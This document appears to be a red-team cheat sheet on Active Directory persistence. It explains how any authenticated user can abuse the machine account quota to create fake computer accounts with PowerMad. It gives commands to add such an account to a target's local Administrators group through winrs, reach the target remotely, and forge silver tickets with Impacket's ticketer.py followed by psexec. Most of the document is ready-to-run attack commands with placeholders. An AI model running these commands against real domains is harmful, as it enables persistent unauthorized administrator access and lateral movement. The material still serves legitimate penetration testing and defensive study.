# Computer accounts

Every authenticated user can join up to 10 computers to a domain because of the ms-DS-MachineAccountQuota.  
This can be leveraged to create fake computer accounts with no password expiration date as there is not a real computer joined to the domain.

# Enter PowerMad

<https://github.com/Kevin-Robertson/Powermad>

PowerMad can be used to add fake computer accounts to the domain and use this as a persistence mechanism for later access by adding them to the Local Administrators group.

```
Import-Module .\Powermad.psd1
$machine_account_password = ConvertTo-SecureString <PASSWORD> –AsPlainText -Force
New-MachineAccount –MachineAccount <FAKEPC> -Password $machine_account_password -Verbose
```

This fake computer account can be added to the target’s computer local administrators group via:

```
winrs –r:<TARGETCOMPUTER> net localgroup administrators ”<FAKECOMPUTERACCOUNT>” /add
Get-NetLocalGroup –ComputerName <TARGET> -API –GroupName Administrators
```

This fake computer account has a known password that will never expire and has local administrator access to the target’s computer. This can be abused via:

```
runas /user:<FAKECOMPUTERACCOUNT> /netonly cmd.exe
# Under the new powershell prompt
winrs –r:<TARGETCOMPUTER> cmd.exe
```

# Silver tickets

Remember that Silver Tickets can be created with machine accounts in order to maintain access to the Machine. In this case to keep access to the target’s computer.

<https://github.com/SecureAuthCorp/impacket/blob/master/examples/ticketer.py>

In order to create silver tickets using the machine account hash, Impacket's ticketer can be used:

```
ticketer.py –aesKey <MACHINE_ACCOUNT_HASH> -domain-sid <SID> -domain <DOMAIN_FQDN> -spn <SPN> <ANYUSER>
export KRB5CCNAME=<ANYUSER>.ccache
psexec.py –k –no-pass <DOMAIN>/<ANYUSER>@<TARGET_COMPUTER> -dc-ip <DC_IP>
```

```

```